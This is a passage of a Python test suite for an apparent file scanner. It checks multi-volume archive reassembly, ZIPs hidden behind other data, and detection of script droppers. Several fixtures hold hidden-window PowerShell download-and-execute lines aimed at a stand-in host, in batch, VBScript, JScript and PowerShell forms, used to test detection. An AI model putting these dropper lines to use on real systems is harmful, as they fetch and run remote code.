        firsts = [c for c in report.children if c.filename == "a.part1.rar"]
        assert [_hashes(c) for c in firsts] == [wanted[i] for i in order]
    # Packed the wrong way round, what the headers say still decides.
    files = [(f"{i}/a.part{n}.rar", sets[i][n - 1]) for n in (3, 2, 1) for i in (0, 1)]
    report = analyse(write("b.zip", _zip_bytes(files)))
    assert [_hashes(c) for c in report.children if c.filename == "a.part1.rar"] == wanted[:2]


def test_an_archive_cut_by_7_zip_is_put_together(tmp_path):
    files = [("a.txt", _TEXT), ("up.exe", _HELD)]
    for kind, whole in (("7z", _build_7z(files)), ("zip", _zip_bytes(files)), ("rar", _rar5([_rar5_file(n, d) for n, d in files]))):
        size = len(whole) // 5 + 1
        parts = [whole[i:i + size] for i in range(0, len(whole), size)]
        first = _written(tmp_path / kind, [f"a.{kind}.{i + 1:03d}" for i in range(5)], parts)
        report = analyse(first)
        assert _hashes(report) == {_sha256_of(d) for _, d in files}, kind
        assert report.data["archive"]["volumes"] == {"read": 5}
        (first.parent / f"a.{kind}.003").unlink()
        report = analyse(first)
        assert report.data["archive"]["volumes"] == {"read": 2} and report.thin(), kind


def test_several_files_read_as_one_read_like_one(tmp_path):
    chance = random.Random(480)
    pieces = [chance.randbytes(n) for n in (10, 1, 0, 300, 7)]
    first = _written(tmp_path / "in", [f"a.7z.{i:03d}" for i in range(1, 6)], pieces)
    beside, whole = volumes_module.Beside(first), b"".join(pieces)
    paths = beside.plain()
    assert [p.name for p in paths] == [f"a.7z.{i:03d}" for i in range(1, 6)]
    joined, plain = volumes_module.Joined([beside.handle(p) for p in paths]), io.BytesIO(whole)
    for _ in range(500):
        at, size = chance.randrange(0, 340), chance.randrange(0, 340)
        assert joined.seek(at) == plain.seek(at) and joined.read(size) == plain.read(size)
        assert joined.tell() == plain.tell()
    assert joined.seek(-5, 2) == len(whole) - 5 and joined.read() == whole[-5:]
    beside.close()
    assert volumes_module.Beside(first.parent / "a.7z.002").plain() == [first.parent / "a.7z.002"]


@pytest.mark.parametrize("name, numbered, old", [
    ("a.part1.rar", "a.part2.rar", "a.part1.r00"), ("a.part001.rar", "a.part002.rar", None), ("a.r98", None, "a.r99"), ("a.part09.rar", "a.part10.rar", None), ("a.part9.exe", "a.part10.rar", None),
    ("a.rar", None, "a.r00"), ("a.EXE", None, "a.r00"), ("a.r00", None, "a.r01"), ("a.R99", None, "a.S00"), ("a.z99", None, None),
    ("2024 a.part1 (1).rar", "2024 a.part1 (2).rar", None), ("a", None, None)])
def test_what_the_next_volume_is_called(name, numbered, old):
    assert volumes_module._next_numbered(name) == numbered
    if old or numbered is None:
        assert volumes_module._next_old(name) == old


def test_the_first_volume_is_known_by_its_name_when_nothing_says_so(tmp_path):
    names = {"a.rar": True, "a.part1.rar": True, "a.part01.exe": True, "a.part2.rar": False, "a.r00": False}
    assert {n: volumes_module.is_first(n) for n in names} == names
    # RAR 2 has no mark for it.
    parts = _cut_rar(4, [("a.txt", b"x" * 500), ("up.exe", _HELD), ("b.txt", b"y" * 50)], (500, 9000), numbered=False, first=False)
    first = _written(tmp_path / "in", _old_names(3), parts)
    assert len(_hashes(analyse(first))) == 3
    assert _hashes(analyse(first.parent / "a.r00")) == {_sha256_of(_HELD)}


def test_volumes_that_were_tampered_with_cost_nothing_but_themselves(tmp_path):
    chance = random.Random(4800)
    for version in (4, 5):
        parts = _cut_rar(version, _packed_members(f"rar {version}, solid"), (400, 400, 400))
        for turn in range(60):
            broken = [bytearray(p) for p in parts]
            for _ in range(3):
                part = chance.choice(broken)
                part[chance.randrange(7, min(len(part), 120))] = chance.randrange(256)
            _written(tmp_path / "in", _numbered_names(len(parts)), broken)
            report = analyse(tmp_path / "in" / "a.part1.rar")
            assert "archive" not in report.errors


# ------------------------------- a cut ZIP, one with something before it, and errors (v0.7.49)


def _cut_zip(files, sizes, comment=b"", mark=True):
    """A ZIP in parts, as `zip -s` writes one: each file is counted from the
    start of the part it begins in, and so is the directory."""
    out, starts, whole = [], [], bytearray(b"PK\x07\x08" if mark else b"")
    for name, data in files:
        starts.append(len(whole))
        packed = zlib.compressobj(9, zlib.DEFLATED, -15)
        packed = packed.compress(data) + packed.flush()
        whole += struct.pack("<4s5H3I2H", b"PK\x03\x04", 20, 0, 8, 0, 33, zlib.crc32(data), len(packed), len(data), len(name), 0)
        whole += name.encode() + packed
        out.append((name, data, packed))
    cuts = [0]
    for size in sizes:
        cuts.append(cuts[-1] + size)

    def place(at):
        part = max(i for i, cut in enumerate(cuts) if cut <= at)
        return part, at - cuts[part]
    directory = len(whole)
    for (name, data, packed), start in zip(out, starts):
        part, offset = place(start)
        whole += struct.pack("<4s6H3I5H2I", b"PK\x01\x02", 20, 20, 0, 8, 0, 33, zlib.crc32(data), len(packed), len(data), len(name),
                             0, 0, part, 0, 0, offset) + name.encode()
    part, offset = place(directory)
    last = len(cuts) - 1
    whole += struct.pack("<4s4H2IH", b"PK\x05\x06", last, part, len(files), len(files), len(whole) - directory, offset, len(comment)) + comment
    assert cuts[-1] < len(whole)
    return [bytes(whole[a:b]) for a, b in zip(cuts, [*cuts[1:], len(whole)])]


def _zip_names(count):
    return [f"a.z{i + 1:02d}" for i in range(count - 1)] + ["a.zip"]


_CUT = [("a.txt", _TEXT), ("sub/up.exe", _HELD), ("b.bin", random.Random(49).randbytes(5000)), ("c.txt", b"the last")]


@pytest.mark.parametrize("sizes", [(9000,), (100, 7, 5000), (3000,) * 6, (40,) * 120], ids=len)
def test_a_zip_cut_in_parts_is_read_from_either_end(tmp_path, sizes):
    parts = _cut_zip(_CUT, sizes, comment=b"a comment")
    _written(tmp_path / "in", _zip_names(len(parts)), parts)
    for name in ("a.zip", "a.z01"):
        report = analyse(tmp_path / "in" / name)
        assert _hashes(report) == {_sha256_of(d) for _, d in _CUT}, name
        assert report.data["archive"]["volumes"] == {"read": len(parts)}
        assert not report.thin() and "unrecognised_format" not in {f["key"] for f in report.findings}


def test_a_directory_cut_in_two_is_read(tmp_path):
    whole = _cut_zip(_CUT, (100,))
    size = sum(map(len, whole))
    for cut in (size - 40, size - 100, size - 200):
        parts = _cut_zip(_CUT, (cut,))
        _written(tmp_path / "in", _zip_names(2), parts)
        assert _hashes(analyse(tmp_path / "in" / "a.zip")) == {_sha256_of(d) for _, d in _CUT}, cut


def test_a_cut_zip_without_all_its_parts_gives_what_is_there(tmp_path):
    parts = _cut_zip(_CUT, (9000, 9000, 1000))
    folder = tmp_path / "in"
    _written(folder, _zip_names(4), parts)
    (folder / "a.z03").unlink()
    assert analyse(folder / "a.z01").data["archive"]["volumes"] == {"read": 2}
    (folder / "a.z02").unlink()
    first, last = analyse(folder / "a.z01"), analyse(folder / "a.zip")
    assert _sha256_of(_TEXT) in _hashes(first)
    for report in (first, last):
        assert report.data["filetype"]["family"] == "zip"
        assert "not all of them are beside it" in " ".join(report.thin().values())
    # The last part of another set, which has as many or fewer.
    for sizes, there in (((20, 20, 20), 2), ((20,), 1)):
        _written(folder, _zip_names(4), parts)
        (folder / "a.zip").write_bytes(_cut_zip([("x.txt", b"another")], sizes)[-1])
        report = analyse(folder / "a.z01")
        assert {_sha256_of(d) for _, d in _CUT[:there]} <= _hashes(report)
        assert "were looked for" in " ".join(report.thin().values())


def test_more_parts_than_there_should_be_and_a_whole_zip_of_that_name(tmp_path):
    folder = tmp_path / "in"
    _written(folder, _zip_names(3), _cut_zip(_CUT, (9000, 9000)))
    (folder / "a.z03").write_bytes(b"of an older set")
    for name in ("a.zip", "a.z01"):
        report = analyse(folder / name)
        assert report.data["archive"]["volumes"] == {"read": 3} and not report.thin()
    (folder / "b.z01").write_bytes(_zip_bytes(_CUT))
    report = analyse(folder / "b.z01")
    assert _hashes(report) == {_sha256_of(d) for _, d in _CUT} and not report.thin()
    assert "volumes" not in report.data["archive"]


def test_two_cut_zips_in_an_archive_are_not_mixed_up(write):
    other = [("d.txt", b"d" * 900), ("e.txt", b"e" * 900)]
    files = [(f"{n}/{name}", part) for n, content in enumerate((_CUT, other))
             for name, part in zip(_zip_names(3), _cut_zip(content, (30, 40)))]
    report = analyse(write("a.7z", _build_7z(files)))
    lasts = [c for c in report.children if c.filename == "a.zip"]
    assert [_hashes(c) for c in lasts] == [{_sha256_of(d) for _, d in content} for content in (_CUT, other)]


@pytest.mark.parametrize("change", [
    lambda b: b[:-22] + b[-22:-18] + b"\0\0" + b[-16:], lambda b: b + b"x", lambda b: b[:-20], lambda b: b[-30:],
    lambda b: b.replace(b"PK\x01\x02", b"PK\x01\x03", 1), lambda b: b[:-16] + b"\x09\0" + b[-14:],
    lambda b: b[:-14] + b"\x09\0" + b[-12:]], ids=["not cut", "more behind it", "no end", "no directory", "no mark", "begins later", "more here"])
def test_what_only_looks_like_the_last_part_is_not_one(change):
    last = _cut_zip(_CUT, (9000,))[-1]
    read = lambda data: (lambda at, size: data[at:at + size])
    assert installers_module.cut_zip(read(last), len(last)) == 1
    changed = change(last)
    assert installers_module.cut_zip(read(changed), len(changed)) == 0


def test_a_zip_with_something_before_it_is_opened(write):
    """Explorer, Word and WinRAR open one all the same."""
    packed = _zip_bytes([("a.txt", _TEXT), ("up.exe", _HELD)])
    for name in ("a.zip", "a.ZIP", "a.docx"):
        report = analyse(write(name, b"\x11\x22 something" * 9 + packed))
        assert report.data["filetype"]["family"] == "zip"
        assert _hashes(report) == {_sha256_of(_TEXT), _sha256_of(_HELD)}
    assert analyse(write("b.bin", b"PK00" + packed)).data["filetype"]["family"] == "zip"


def test_a_script_with_a_zip_behind_it_is_read_as_both(write):
    script = b"@echo off\r\npowershell -w hidden -nop -c \"IEX (New-Object Net.WebClient).DownloadString('http://a.test/a')\"\r\nexit\r\n"
    alone = analyse(write("a.bat", script))
    report = analyse(write("b.bat", script + _zip_bytes([("up.exe", _HELD)])))
    assert {f["key"] for f in alone.findings if f["severity"] == "medium"} <= {f["key"] for f in report.findings}
    assert _finding_of(alone, "script_dropper") and _sha256_of(_HELD) in _hashes(report)
    assert "self_extracting" not in {f["key"] for f in analyse(write("c.txt", b"PK\x05\x06" + _TEXT)).findings}


_BATCH_DROPPER = (b"@echo off\r\npowershell -w hidden -nop -c \"IEX (New-Object Net.WebClient).DownloadString('http://a.test/a')\"\r\n"
            b"exit /b\r\n")


def _noise(size, seed=490):
    return random.Random(seed).randbytes(size).replace(b"\n", b"\1")


@pytest.mark.parametrize("name, data", [
    ("a.bat", _BATCH_DROPPER + _noise(200)), ("a.bat", _BATCH_DROPPER + _noise(9000)), ("a.CMD", _BATCH_DROPPER[:-2] + b"\x1a" + _noise(300)),
    ("a.txt", _BATCH_DROPPER + _noise(200)), ("a", _BATCH_DROPPER + _noise(9000)), ("a.txt", _BATCH_DROPPER + b"\xff" * 90),
    ("a.bat", _noise(300) + b"\r\n" + _BATCH_DROPPER), ("a.bat", _noise(9000) + b"\r\n" + _BATCH_DROPPER),
    ("a.cmd", _BATCH_DROPPER[:11] + b":: " + _noise(5000) + b"\r\n" + _BATCH_DROPPER[11:]),
    ("a.bat", b"\xff\xfe&cls\r\n" + _BATCH_DROPPER), ("a.txt", b"\xfe\xff" + _BATCH_DROPPER)], ids=[str(n) for n in range(11)])
def test_a_script_is_read_whatever_is_put_around_it(write, name, data):
    """Windows goes through a batch file line by line, and what is no command
    does not stop it."""
    report = analyse(write(name, data))
    assert _finding_of(report, "script_dropper")["severity"] == "medium"
    if name == "a.txt" and len(data) > 300:
        assert report.data["script"]["text_before_other_data"] and abs(report.data["script"]["bytes_read"] - len(_BATCH_DROPPER)) <= 40


@pytest.mark.parametrize("name, code", [
    ("a.vbs", b'CreateObject("WScript.Shell").Run "powershell -w hidden IEX (New-Object Net.WebClient).DownloadString(\'http://a.test/a\')", 0\r\n'),
    ("a.JS", b'new ActiveXObject("WScript.Shell").Run("powershell -w hidden IEX (New-Object Net.WebClient).DownloadString(\'http://a.test/a\')");\r\n'),
    ("a.ps1", b"IEX (New-Object Net.WebClient).DownloadString('http://a.test/a')\r\n")])
def test_a_script_in_another_code_page_is_read_by_its_name(write, name, code):
    """Russian or Chinese in its comments, and not as UTF-8."""
    comment = {"a.vbs": b"' ", "a.JS": b"// ", "a.ps1": b"# "}[name]
    for text, page in (("\u041f\u0440\u0438\u0432\u0435\u0442, \u043c\u0438\u0440 ", "cp1251"), ("\u4f60\u597d\u4e16\u754c ", "gbk")):
        data = (comment + text.encode(page) * 9 + b"\r\n") * 30 + code
        assert _finding_of(analyse(write(name, data)), "script_dropper")
        assert _finding_of(analyse(write(name, code + data)), "script_dropper")


def test_the_last_words_before_other_data_are_read(write):
    line = _BATCH_DROPPER[11:_BATCH_DROPPER.index(b"\r\nexit")]
    for front in (line, "rem \u043f\u0440\u0438\u0432\u0435\u0442, \u043c\u0438\u0440\r\n".encode() * 6 + line,
                  "rem a caf\u00e9 in a naive town, once\r\n".encode("cp1252") * 6 + line):
        assert scripts_module.text_before(front + b"\x1a" * 60).startswith(front)
        report = analyse(write("a.txt", front + b"\x1a" + _noise(400)))
        assert _finding_of(report, "script_dropper")


def test_text_in_front_of_other_data_is_read_as_far_as_it_goes():
    chance = random.Random(491)
    for _ in range(300):
        front = b"some line of text\r\n" * chance.randrange(0, 9)
        found = scripts_module.text_before(front + chance.randbytes(400))
        assert found[:len(front)] == front[:len(found)] and (abs(len(found) - len(front)) <= 40 or not found)
        assert not found or len(found) >= 24
    assert scripts_module.text_before(b"all of it\n" * 9) == b"all of it\n" * 9
    assert scripts_module.text_before(b"") == b""


def test_what_is_utf_16_is_still_read_as_that():
    for text in ("Write-Host 'hello, all of you'\r\n" * 3, "\u041f\u0440\u0438\u0432\u0435\u0442, \u043c\u0438\u0440\r\n" * 9, "\u4f60\u597d\u4e16\u754c" * 20):
        assert scripts_module.decode(b"\xff\xfe" + text.encode("utf-16-le")) == text
        assert scripts_module.decode(b"\xfe\xff" + text.encode("utf-16-be")) == text


def test_a_program_written_in_a_batch_file_is_found_whatever_is_in_front(write):
    body = _noise(500) + b"\r\n-----BEGIN CERTIFICATE-----\r\n" + base64.encodebytes(_HELD) + b"-----END CERTIFICATE-----\r\n"
    assert _sha256_of(_HELD) in _hashes(analyse(write("a.bat", body)))


def _short_extra(size):
    """A ZIP whose first file has the mark of a 64-bit size, and none."""
    data = bytearray(_zip_bytes([("a.txt", _TEXT), ("up.exe", _HELD)]))
    at, end = data.index(b"PK\x01\x02"), data.rindex(b"PK\x05\x06")
    data[end + 12:end + 16] = struct.pack("<I", struct.unpack_from("<I", data, end + 12)[0] + size)
    data[at + 30:at + 32] = struct.pack("<H", size)
    data[at + 51:at + 51] = b"\x01\x00\x00"[:size]
    return bytes(data)


@pytest.mark.parametrize("size", [2, 3])
def test_a_size_that_is_announced_and_not_there_ends_nothing(write, size):
    """It ended the scan, and that of every file after it."""
    report = analyse(write("a.exe", _STUB + _short_extra(size)))
    assert not report.errors.get("carve") and _sha256_of(_HELD) in _hashes(report)


def test_an_error_in_what_looks_behind_a_program_costs_only_that(write, monkeypatch):
    def fails(*args):
        raise struct.error("bad char in struct format")
    monkeypatch.setattr(carve_module, "find", fails)
    report = analyse(write("a.exe", _STUB + _zip_bytes([("up.exe", _HELD)])))
    assert "struct format" in report.errors["carve"] and "entropy" in report.data and report.findings


@pytest.mark.parametrize("jobs", [1, 2])
def test_an_error_nobody_foresaw_costs_only_the_file_that_made_it(tmp_path, monkeypatch, jobs, capsys):
    folder = tmp_path / "in"
    folder.mkdir()
    for name in ("1.txt", "2.txt", "3.txt"):
        (folder / name).write_bytes(_TEXT)
    real = parallel_module.analyse

    def fails(path, *args, **kwargs):
        if Path(path).name == "2.txt":
            raise KeyError("something")
        return real(path, *args, **kwargs)
    if jobs == 1:       # another process has the real one
        monkeypatch.setattr(parallel_module, "analyse", fails)
    reports = analyse_directory(folder, jobs=jobs)
    assert [r.filename for r in reports] == ["1.txt", "2.txt", "3.txt"]
    if jobs == 1:
        assert parallel_module.UNFORESEEN in reports[1].errors["scan"] and reports[1].is_unfinished
        assert reports[2].data["hashes"]["sha256"] == _sha256_of(_TEXT)
        assert cli.main(["scan", str(folder), "-q"]) not in (0, None)
        assert cli.main(["scan", str(folder / "2.txt"), "-q"]) not in (0, None)
        assert "Traceback" not in capsys.readouterr().err


def test_an_error_nobody_foresaw_in_a_member_costs_only_the_member(write, monkeypatch):
    real = pipeline_module.analyse

    def fails(path, *args, **kwargs):
        if Path(path).name == "b.txt":
            raise KeyError("something")
        return real(path, *args, **kwargs)
    monkeypatch.setattr(pipeline_module, "analyse", fails)
    report = real(write("a.zip", _zip_bytes([("a.txt", _TEXT), ("b.txt", b"b"), ("up.exe", _HELD)])))
    assert [c.filename for c in report.children] == ["a.txt", "up.exe"]
    assert report.is_unfinished and "KeyError" in report.errors["archive.member 2"]
